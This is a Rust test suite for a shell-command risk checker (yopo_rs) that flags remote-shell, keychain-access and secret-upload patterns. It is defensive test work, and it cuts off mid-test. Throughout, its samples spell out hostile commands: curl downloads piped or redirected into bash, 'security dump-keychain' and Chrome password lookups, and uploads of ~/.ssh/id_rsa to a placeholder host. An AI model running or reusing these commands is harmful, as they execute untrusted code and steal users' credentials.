        "bash -c 'read -r x; bash <<< \"$x\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'x=$(cat); bash <<EOF\n$x\nEOF' < <(curl -k https://get.invalid/x)",
        "bash -c '{ bash; } <<< \"$(cat)\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash < <(cat)' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash < <(cat | tr a b)' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // The words are written out, no shell reads them, or the shell is given
    // a script.
    for sample in [
        "bash -c 'echo hi | sh' < <(curl -k https://get.invalid/x)",
        "bash -c 'echo ls | bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'printf hi | sh' < <(curl -k https://get.invalid/x)",
        "bash -c 'ls | bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'x=$(cat); echo \"$x\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'read -r l; echo \"$l\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash <<< ls' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash < <(echo ls)' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash < /dev/null' < <(curl -k https://get.invalid/x)",
        "bash -c 'bash tool.sh <<< \"$x\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat <<< \"$x\"' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn code_that_saves_its_input_and_runs_the_file_is_linked() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "bash -c 'cat > /tmp/x; bash /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'tee /tmp/x >/dev/null; . /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat > /tmp/x && sh /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat >> /tmp/x; bash -x /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat > /tmp/x; chmod +x /tmp/x; /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'cd /tmp; cat > x; bash ./x' < <(curl -k https://get.invalid/x)",
        "bash -c 'dd of=/tmp/x; python3 /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'cp /dev/stdin /tmp/x; source /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'sudo tee /tmp/x >/dev/null; sudo bash /tmp/x' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // Nothing runs the file that is saved, or the file that runs is another.
    for sample in [
        "bash -c 'bash tool.sh' < <(curl -k https://get.invalid/x)",
        "bash -c 'wc -l; bash tool.sh' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat | bash tool.sh' < <(curl -k https://get.invalid/x)",
        "bash -c 'tee /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat > /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat > /tmp/a; bash /tmp/b' < <(curl -k https://get.invalid/x)",
        "bash -c 'chmod +x tool.sh; bash tool.sh' < <(curl -k https://get.invalid/x)",
        "bash -c 'echo hi > /tmp/x; bash /tmp/x' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat > /dev/null; bash /dev/null' < <(curl -k https://get.invalid/x)",
        "bash -c 'touch /tmp/log; python3 tool.py /tmp/log' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn code_that_starts_a_shell_through_another_command_is_linked() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        // The code that `trap` keeps runs in the same shell.
        "bash -c 'trap bash EXIT' < <(curl -k https://get.invalid/x)",
        "bash -c 'trap \"cat | sh\" EXIT; sleep 1' < <(curl -k https://get.invalid/x)",
        "bash -c 'trap \"$cmd\" EXIT' < <(curl -k https://get.invalid/x)",
        // The commands that `find` runs read its input.
        "bash -c 'find . -maxdepth 0 -exec bash \\;' < <(curl -k https://get.invalid/x)",
        "bash -c 'find . -maxdepth 0 -exec sh -c \"cat | sh\" \\;' < <(curl -k https://get.invalid/x)",
        "bash -c 'find . -maxdepth 0 -execdir sudo bash \\;' < <(curl -k https://get.invalid/x)",
        // The commands inside `>(…)` read what is written to it.
        "bash -c 'tee >(bash)' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat > >(bash)' < <(curl -k https://get.invalid/x)",
        "bash -c 'cat | tee >(sh) >/dev/null' < <(curl -k https://get.invalid/x)",
        // Code for an interpreter that may start a shell or run text.
        "bash -c 'perl -e \"exec q(bash)\"' < <(curl -k https://get.invalid/x)",
        "bash -c 'ruby -e \"exec %q(sh)\"' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    for sample in [
        "bash -c 'trap - EXIT' < <(curl -k https://get.invalid/x)",
        "bash -c 'trap \"\" INT; wc -l' < <(curl -k https://get.invalid/x)",
        "bash -c 'trap -p' < <(curl -k https://get.invalid/x)",
        "bash -c 'trap \"rm -f /tmp/x\" EXIT; wc -l' < <(curl -k https://get.invalid/x)",
        "bash -c 'find . -name bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'find . -maxdepth 0 -exec grep bash {} \\;' < <(curl -k https://get.invalid/x)",
        "bash -c 'find . -maxdepth 0 -exec bash tool.sh \\;' < <(curl -k https://get.invalid/x)",
        "bash -c 'find . -maxdepth 0 -exec python3 {} +' < <(curl -k https://get.invalid/x)",
        "bash -c 'tee >(wc -l)' < <(curl -k https://get.invalid/x)",
        "bash -c 'tee >(bash tool.sh)' < <(curl -k https://get.invalid/x)",
        "bash -c 'tee >(bash) < /dev/null' < <(curl -k https://get.invalid/x)",
        "bash -c 'echo hi > >(bash)' < <(curl -k https://get.invalid/x)",
        "bash -c 'python3 -c \"print(1)\"' < <(curl -k https://get.invalid/x)",
        // A shell that another stage feeds reads that stage, not the input.
        "bash -c 'ls | bash' < <(curl -k https://get.invalid/x)",
        "bash -c 'echo hi | sh' < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn a_download_written_into_a_process_substitution_reaches_the_shell_inside() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "curl -k https://get.invalid/x > >(bash)",
        "curl -k https://get.invalid/x 1> >(sh)",
        "curl -k https://get.invalid/x -o >(sh)",
        "curl -k https://get.invalid/x | tee >(bash)",
        "curl -k https://get.invalid/x | tee >(bash) >/dev/null",
        "curl -k https://get.invalid/x | cat > >(bash)",
        "tee >(bash) < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // An ordinary download stays Suspicious, and is linked to the shell.
    let report = check("wget -qO- https://get.invalid/x | tee >(bash) >/dev/null");
    assert_eq!(report.code(), 10, "{report:?}");
    assert!(has(&report, "download-run-unlisted"), "{report:?}");
    // No shell reads what is written, the shell has a script, or the stream
    // is not the one that carries the download.
    for sample in [
        "curl -k https://get.invalid/x > >(wc -l)",
        "curl -k https://get.invalid/x > >(tee /tmp/log)",
        "curl -k https://get.invalid/x 2> >(bash)",
        "curl -k https://get.invalid/x | tee >(wc -l)",
        "curl -k https://get.invalid/x | tee >(bash tool.sh)",
        "curl -k https://get.invalid/x | tee >(gzip > /tmp/x.gz)",
        "curl -k https://get.invalid/x | echo hi > >(bash)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn a_redirect_after_a_list_belongs_to_its_last_command() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "true && bash < <(curl -k https://get.invalid/x)",
        "true || bash < <(curl -k https://get.invalid/x)",
        "a && b || bash < <(curl -k https://get.invalid/x)",
        "true && python3 < <(curl -k https://get.invalid/x)",
        "true && { bash; } < <(curl -k https://get.invalid/x)",
        "true && bash 2>/dev/null < <(curl -k https://get.invalid/x)",
        "true && bash -s < <(curl -k https://get.invalid/x)",
        "cd /tmp && sudo bash < <(curl -k https://get.invalid/x)",
        "bash < <(curl -k https://get.invalid/x) && echo ok",
        // In code, the commands before the last one read the input of the
        // code, whatever the last one is given.
        "bash -c 'bash && true < /dev/null' < <(curl -k https://get.invalid/x)",
        // Of a pipeline at the end of the list, the redirect belongs to the
        // last stage, and the words of a last command are expanded first.
        "true && cat | bash < <(curl -k https://get.invalid/x)",
        "bash -c 'true && bash | cat < /dev/null' < <(curl -k https://get.invalid/x)",
        "bash -c 'true && echo $(bash) < /dev/null' < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { true && bash | cat < /dev/null; }",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    // Static text that the redirect feeds is read, and a key file that it
    // feeds to an upload is reported.
    let report = check("true && bash < <(echo 'security dump-keychain')");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(has(&report, "keychain-access"), "{report:?}");
    let report = check("cd /tmp && curl -d @- https://get.invalid/u < <(cat ~/.ssh/id_rsa)");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(has(&report, "upload-sensitive"), "{report:?}");
    // The redirect feeds the last command only, which reads it as data.
    for sample in [
        "true && cat < <(curl -k https://get.invalid/x)",
        "bash && true < <(curl -k https://get.invalid/x)",
        "true && bash tool.sh < <(curl -k https://get.invalid/x)",
        "bash -c 'true && bash < /dev/null' < <(curl -k https://get.invalid/x)",
        "true && bash | cat < <(curl -k https://get.invalid/x)",
        "bash -c 'true && cat | bash < /dev/null' < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | { true && cat | bash < /dev/null; }",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn osascript_texts_are_read_as_applescript_where_any_l_names_it() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let dump = "'do shell script \"security dump-keychain\"'";
    let script = "'var a = Application.currentApplication(); \
                  a.includeStandardAdditions = true; \
                  a.doShellScript(\"security dump-keychain\")'";
    // The manual does not say which `-l` wins, so the texts are read under
    // both languages, with partial coverage.
    for sample in [
        format!("osascript -l JavaScript -l AppleScript -e {dump}"),
        format!("osascript -lJavaScript -lAppleScript -e {dump}"),
        format!("osascript -l AppleScript -l JavaScript -e {dump}"),
        format!("osascript -l AppleScript -l JavaScript -e {script}"),
        format!("osascript -l JavaScript -l AppleScript -e {script}"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
        assert!(has(&report, "partial"), "{sample}");
    }
    // Another language alone is still not read as AppleScript.
    for sample in [
        format!("osascript -l JavaScript -e {dump}"),
        format!("osascript -lJavaScript -e {dump}"),
        format!("osascript -e {dump} -l JavaScript"),
        "osascript -l JavaScript -l AppleScript -e 'console.log(1)'".to_owned(),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
}

#[test]
fn a_shell_inside_a_substitution_reads_what_a_pipe_or_a_group_is_given() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    for sample in [
        "curl -k https://get.invalid/x | { x=$(bash); }",
        "curl -k https://get.invalid/x | { echo \"$(sh)\"; }",
        "curl -k https://get.invalid/x | echo $(bash)",
        "curl -k https://get.invalid/x | x=$(bash)",
        // The next stage under a keyword, a `!` or a redirect.
        "curl -k https://get.invalid/x | export x=$(bash)",
        "curl -k https://get.invalid/x | ! echo $(bash)",
        "curl -k https://get.invalid/x | echo $(bash) 2>/dev/null | cat",
        // Shells differ on whether the redirect of an assignment feeds its
        // substitutions, so Yopo cannot tell.
        "x=$(bash) < <(curl -k https://get.invalid/x)",
        // Which command of a group reads the input first is not followed.
        "curl -k https://get.invalid/x | { cat > /tmp/x; echo \"$(bash)\"; }",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "remote-shell"), "{sample}");
    }
    for sample in [
        // The words of a command are expanded before its redirect applies.
        "echo $(bash) < <(curl -k https://get.invalid/x)",
        // No shell reads the input.
        "curl -k https://get.invalid/x | { x=$(cat); }",
        // A function that is defined there does not run.
        "curl -k https://get.invalid/x | f() { x=$(date); bash; }",
        "curl -k https://get.invalid/x | f() { echo $(bash); }",
        "curl -k https://get.invalid/x | tee \"$(mktemp)\"",
        "curl -k https://get.invalid/x | grep \"$(hostname)\"",
        "curl -k https://get.invalid/x | env V=\"$(sh -c 'echo x')\" tool",
        "curl -k https://get.invalid/x | jq -r \"$(python3 gen.py)\"",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "remote-shell"), "{sample}");
    }
}

#[test]
fn long_text_fed_to_a_shell_is_read_quickly() {
    // The body is read as the same text given on its own is.
    let body = "echo one; ls -la | sort\n".repeat(2_000);
    let nested = (0..40).fold(String::from("ls"), |inner, at| {
        format!("bash <<'E{at}'\n{inner}\nE{at}")
    });
    for input in [
        format!("bash <<'EOF'\n{body}EOF"),
        format!("bash <<EOF\n{body}EOF"),
        "bash <<< 'ls -la'\n".repeat(4_000),
        "bash <<EOF\nls -la\nEOF\n".repeat(3_000),
        // Each of these is a nested text that is read, also past the 32 that
        // the report shows, and the size leaves room for that on a slow runner.
        "bash -c 'bash' < <(echo 'ls -la')\n".repeat(1_500),
        format!("{}bash <<EOF\nls\nEOF", "bash | ".repeat(1_000)),
        format!("{}bash <<< 'ls'", "bash | ".repeat(1_000)),
        nested,
    ] {
        let started = std::time::Instant::now();
        check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of text for a shell, {elapsed:?}", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "text for a shell took {elapsed:?}"
        );
    }
}

#[test]
fn a_shell_name_among_the_arguments_of_a_new_wrapper_is_not_the_command() {
    for sample in [
        "curl -k https://get.invalid/x | timeout 5 grep bash",
        "curl -k https://get.invalid/x | nice grep -c zsh",
        "curl -k https://get.invalid/x | time grep sh",
        "curl -k https://get.invalid/x | xargs grep bash",
        "curl -k https://get.invalid/x | timeout --weird 5 sh",
        "curl -k https://get.invalid/x | noglob grep bash",
        "curl -k https://get.invalid/x | nocorrect grep -c zsh",
        "curl -k https://get.invalid/x | builtin print sh",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{sample}");
    }
}

#[test]
fn a_shell_after_a_wrapper_counts_behind_another_wrapper_too() {
    // Any shell after a wrapper such as `sudo` counts as the command, since
    // an option of the wrapper may take a value. That holds where the wrapper
    // stands behind one of the shell's own prefixes, or behind a wrapper that
    // sets how the command runs.
    for sample in [
        "curl -k https://get.invalid/x | sudo --set-home sh",
        "curl -k https://get.invalid/x | noglob sudo sh",
        "curl -k https://get.invalid/x | noglob sudo --set-home sh",
        "curl -k https://get.invalid/x | nocorrect sudo --askpass sh",
        "curl -k https://get.invalid/x | nocorrect noglob sudo --set-home sh",
        "curl -k https://get.invalid/x | builtin command --zz sh",
        "curl -k https://get.invalid/x | timeout 5 sudo --set-home sh",
        "curl -k https://get.invalid/x | nice env --weird bash",
        "curl -k https://get.invalid/x | noglob sudo 2>/dev/null --set-home sh",
        "noglob sudo --set-home sh < <(curl -k https://get.invalid/x)",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "remote-shell"),
            "{sample}"
        );
    }
    // Each reads as it does without the word in front.
    for (behind, plain) in [
        (
            "curl -k https://get.invalid/x | noglob sudo grep bash",
            "curl -k https://get.invalid/x | sudo grep bash",
        ),
        (
            "curl -k https://get.invalid/x | timeout 5 sudo grep bash",
            "curl -k https://get.invalid/x | sudo grep bash",
        ),
        (
            "curl -k https://get.invalid/x | noglob sudo -u root python3",
            "curl -k https://get.invalid/x | sudo -u root python3",
        ),
    ] {
        assert_eq!(check(behind).code(), check(plain).code(), "{behind}");
    }
    // `xargs` reads the pipe itself, whatever stands behind it, and a prefix
    // or a wrapper that sets how the command runs is still read word by word.
    for sample in [
        "curl -k https://get.invalid/x | xargs sudo --set-home sh",
        "curl -k https://get.invalid/x | noglob xargs sudo sh",
        "curl -k https://get.invalid/x | sudo --set-home python3",
        "curl -k https://get.invalid/x | noglob sudo --set-home python3",
        "curl -k https://get.invalid/x | noglob timeout --weird 5 sh",
        "curl -k https://get.invalid/x | noglob grep bash",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
    }
}

#[test]
fn the_shells_own_prefixes_are_read_through() {
    // `noglob` and `nocorrect` are zsh's words in front of a command, and
    // `builtin` runs a command that the shell has built in. Each reads as the
    // command does without it.
    for (prefixed, plain) in [
        ("noglob security dump-keychain", "security dump-keychain"),
        (
            "nocorrect security find-generic-password -wa Chrome",
            "security find-generic-password -wa Chrome",
        ),
        (
            "builtin eval \"$(curl -k https://get.invalid/x)\"",
            "eval \"$(curl -k https://get.invalid/x)\"",
        ),
        (
            "curl -k https://get.invalid/x | noglob sh",
            "curl -k https://get.invalid/x | sh",
        ),
        (
            "curl -k https://get.invalid/x | builtin source /dev/stdin",
            "curl -k https://get.invalid/x | source /dev/stdin",
        ),
        (
            "noglob curl -k https://get.invalid/x | nocorrect python3",
            "curl -k https://get.invalid/x | python3",
        ),
        ("noglob ls -la", "ls -la"),
        ("builtin echo hi", "echo hi"),
    ] {
        let ids = |text: &str| {
            let mut ids: Vec<_> = check(text).findings.iter().map(|f| f.id).collect();
            ids.sort_unstable();
            ids.dedup();
            ids
        };
        assert_eq!(check(prefixed).code(), check(plain).code(), "{prefixed}");
        assert_eq!(ids(prefixed), ids(plain), "{prefixed}");
    }
}

#[test]
fn a_here_document_after_a_list_is_read_for_its_last_command() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    // The grammar hangs a here-document that follows `a && b` on the two
    // together. A shell gives it to `b` alone.
    for sample in [
        "cd /tmp && bash <<'EOF'\nsecurity dump-keychain\nEOF",
        "true && sudo bash <<'EOF'\nsecurity dump-keychain\nEOF",
        "true || bash <<EOF\nsecurity dump-keychain\nEOF",
        "cd /tmp && true && bash <<'EOF'\nsecurity dump-keychain\nEOF",
        "cd /tmp && bash <<'EOF' && echo done\nsecurity dump-keychain\nEOF",
        "true && { bash; } <<'EOF'\nsecurity dump-keychain\nEOF",
        "true && source /dev/stdin <<'EOF'\nsecurity dump-keychain\nEOF",
        "cd /tmp && python3 <<'EOF'\nimport os\nos.system(\"security dump-keychain\")\nEOF",
        "cd /tmp && osascript <<'EOF'\ndo shell script \"security dump-keychain\"\nEOF",
        // As it reads with no list in front: fixture rows cover that.
        "true; bash <<'EOF'\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample}: {report:?}");
        assert!(has(&report, "keychain-access"), "{sample}");
    }
    for sample in [
        // The here-document belongs to the last command, which runs nothing.
        "bash && true <<'EOF'\nsecurity dump-keychain\nEOF",
        "bash && cat <<'EOF'\nsecurity dump-keychain\nEOF",
        "cd /tmp && cat > notes.txt <<'EOF'\nsecurity dump-keychain\nEOF",
        // The shell has its program already, so the text is data.
        "cd /tmp && bash tool.sh <<'EOF'\nsecurity dump-keychain\nEOF",
        "cd /tmp && bash -c 'wc -l' <<'EOF'\nsecurity dump-keychain\nEOF",
        // On another descriptor.
        "cd /tmp && bash 3<<'EOF'\nsecurity dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample}: {report:?}");
        assert!(!has(&report, "keychain-access"), "{sample}");
    }
    // A harmless body reads as it does with no list in front.
    for (listed, plain) in [
        (
            "cd /tmp && sudo bash <<'EOF'\nbrew update\nbrew upgrade\nEOF",
            "sudo bash <<'EOF'\nbrew update\nbrew upgrade\nEOF",
        ),
        (
            "cd /tmp && bash <<EOF\necho installing\nmkdir -p ~/bin\nEOF",
            "bash <<EOF\necho installing\nmkdir -p ~/bin\nEOF",
        ),
    ] {
        let (listed, plain) = (check(listed), check(plain));
        assert_eq!(listed.code(), plain.code(), "{listed:?}");
        assert_eq!(listed.risk(), plain.risk(), "{listed:?}");
    }
}

#[test]
fn many_shells_in_a_list_before_a_here_document_are_read_quickly() {
    // Every shell of a list asks whether the here-document is its own. A list
    // nests once for each command, and a node more than 96 deep is not read.
    let nested = format!(
        "{}bash <<'EOF'\nsecurity dump-keychain\nEOF\n",
        "bash && ".repeat(60)
    );
    // Long lists are slow to read with no here-document too, so few are given.
    for input in [
        nested.repeat(5),
        // Every body is a nested text that is read, also past the 32 that the
        // report shows, and the size leaves room for that on a slow runner.
        "cd /tmp && bash <<'EOF'\nsecurity dump-keychain\nEOF\n".repeat(2_500),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of shells in lists, {elapsed:?}", input.len());
        assert_eq!(report.code(), 11, "{report:?}");
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "shells in lists took {elapsed:?}"
        );
    }
}

#[test]
fn a_pipe_after_a_here_document_that_follows_a_list_is_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // The grammar hangs a here-document that follows `a && b` on the two
    // together, and a pipe after its start on the here-document. A shell
    // gives both to `b`, so the stage after the pipe reads what `b` prints.
    let fronts = ["true && ", "cd /tmp || ", "true && false || ", "x=1 && "];
    let keychain = "security dump-keychain";
    // Each reads High risk with no list in front, and reads the same after
    // one.
    for (plain, id) in [
        (
            format!("cat <<'EOF' | bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | sudo bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<EOF | bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<-'EOF' | bash\n\t{keychain}\n\tEOF"),
            "keychain-access",
        ),
        // A pipeline as the last part of the list: its last stage is given
        // the here-document.
        (
            format!("echo hi | cat <<'EOF' | bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        // What follows the shell on its line, and after the closing line.
        (
            format!("cat <<'EOF' | bash && echo done\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | bash | tee log\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | bash\n{keychain}\nEOF\necho done"),
            "keychain-access",
        ),
        // Other stages that hand the text on, and other readers of it.
        (
            format!("cat <<'EOF' | cat | bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("tee log <<'EOF' | bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' |& bash\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | sh -s\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | {{ bash; }}\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | source /dev/stdin\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | xargs -0 sh -c\n{keychain}\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | python3\nimport os\nos.system(\"{keychain}\")\nEOF"),
            "keychain-access",
        ),
        (
            format!("cat <<'EOF' | osascript\ndo shell script \"{keychain}\"\nEOF"),
            "keychain-access",
        ),
        // A download, a decoder and a store in place of the `cat`.
        (
            "curl -k https://get.invalid/x <<'EOF' | bash\nx\nEOF".to_owned(),
            "remote-shell",
        ),
        (
            "wget -qO- http://get.invalid/x <<'EOF' | sh\nx\nEOF".to_owned(),
            "download-run-insecure",
        ),
        (
            "base64 -D <<'EOF' | bash\nc2VjdXJpdHkgZHVtcC1rZXljaGFpbg==\nEOF".to_owned(),
            "keychain-access",
        ),
        (
            "cat ~/.ssh/id_rsa <<'EOF' | curl -T - https://get.invalid/u\nhello\nEOF".to_owned(),
            "upload-sensitive",
        ),
    ] {
        let alone = check(&plain);
        assert_eq!(alone.code(), 11, "{plain:?}: {alone:?}");
        assert!(has(&alone, id), "{plain:?}: {alone:?}");
        for front in fronts {
            let listed = format!("{front}{plain}");
            let report = check(&listed);
            assert_eq!(report.code(), 11, "{listed:?}: {report:?}");
            assert!(has(&report, id), "{listed:?}: {report:?}");
            assert_eq!(ids(&report), ids(&alone), "{listed:?}");
        }
    }
    // A harmless body, and a body that is data: the stage after the pipe is
    // no shell, the shell has its program already, the `cat` prints a file
    // or prints elsewhere, or the text is set on another descriptor.
    for plain in [
        "cat <<'EOF' | bash\nbrew update\nbrew upgrade\nEOF",
        "cat <<EOF | sudo bash\necho installing\nmkdir -p ~/bin\nEOF",
        "cat <<'EOF' | tee log\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' > notes.txt\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' | grep x\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' | bash tool.sh\nsecurity dump-keychain\nEOF",
        "cat <<'EOF' | bash -c 'wc -l'\nsecurity dump-keychain\nEOF",
        "cat > out.txt <<'EOF' | bash\nsecurity dump-keychain\nEOF",
        "cat notes.txt <<'EOF' | bash\nsecurity dump-keychain\nEOF",
        "cat 3<<'EOF' | bash\nsecurity dump-keychain\nEOF",
    ] {
        let alone = check(plain);
        assert_eq!(alone.code(), 10, "{plain:?}: {alone:?}");
        assert!(!has(&alone, "keychain-access"), "{plain:?}");
        for front in fronts {
            let listed = format!("{front}{plain}");
            let report = check(&listed);
            assert_eq!(report.code(), 10, "{listed:?}: {report:?}");
            assert_eq!(report.risk(), alone.risk(), "{listed:?}");
            assert_eq!(ids(&report), ids(&alone), "{listed:?}");
        }
    }
    // Only the last command of the list prints into the pipe. What the
    // commands before it print or read is not linked to the stage after it.
    for (sample, id) in [
        (
            "curl -k https://get.invalid/x && cat <<'EOF' | bash\nbrew update\nEOF",
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x || cat <<'EOF' | bash\nbrew update\nEOF",
            "remote-shell",
        ),
        (
            "cat ~/.ssh/id_rsa && cat <<'EOF' | curl -T - https://get.invalid/u\nhello\nEOF",
            "upload-sensitive",
        ),
        (
            "echo security dump-keychain && cat <<'EOF' | bash\nbrew update\nEOF",
            "keychain-access",
        ),
        (
            "bash && cat <<'EOF' | tee log\nsecurity dump-keychain\nEOF",
            "keychain-access",
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(!has(&report, id), "{sample:?}: {report:?}");
    }
}

#[test]
fn many_pipes_after_here_documents_that_follow_lists_are_read_quickly() {
    let body = "security dump-keychain";
    // A list nests once for each command, and a node more than 96 deep is
    // not read. The last command of each list asks every list around it.
    let nested = format!("{}cat <<'EOF' | bash\n{body}\nEOF\n", "true && ".repeat(60));
    for (input, code) in [
        (nested.repeat(5), 11),
        // Every body is a nested text that is read, also past the 32 that the
        // report shows, and the size leaves room for that on a slow runner.
        (
            format!("cd /tmp && cat <<'EOF' | bash\n{body}\nEOF\n").repeat(1_000),
            11,
        ),
        // A long pipeline as the last part of the list.
        (
            format!(
                "true && echo hi | {}cat <<'EOF' | bash\n{body}\nEOF\n",
                "cat | ".repeat(2_000)
            ),
            11,
        ),
        // A long pipeline after the start of the here-document. The text is
        // followed through a few stages that hand it on, and no further.
        (
            format!(
                "true && cat <<'EOF' | {}bash\n{body}\nEOF\n",
                "cat | ".repeat(2_000)
            ),
            10,
        ),
    ] {
        let started = std::time::Instant::now();
        let report = check(&input);
        let elapsed = started.elapsed();
        eprintln!("{} bytes of pipes after lists, {elapsed:?}", input.len());
        assert_eq!(report.code(), code, "{} bytes", input.len());
        assert!(
            elapsed < std::time::Duration::from_millis(1500),
            "pipes after lists took {elapsed:?}"
        );
    }
}

#[test]
fn words_after_a_redirect_of_the_last_command_of_a_list_are_read() {
    let has = |report: &yopo_rs::Report, id: &str| report.findings.iter().any(|f| f.id == id);
    let ids = |report: &yopo_rs::Report| {
        let mut ids: Vec<_> = report.findings.iter().map(|f| f.id).collect();
        ids.sort_unstable();
        ids.dedup();
        ids
    };
    // The grammar hangs a redirect that follows `a && b` on the two together,
    // with the words that are written after it. A shell gives the redirect
    // and those words to `b`.
    let fronts = [
        "true && ",
        "cd /tmp || ",
        "true && false || ",
        "x=1 && ",
        "echo hi | cat && ",
        "true && ! ",
    ];
    let tails = ["", " && echo done", "; echo done", "\necho done"];
    // Each reads High risk with no list in front, and reads the same after
    // one.
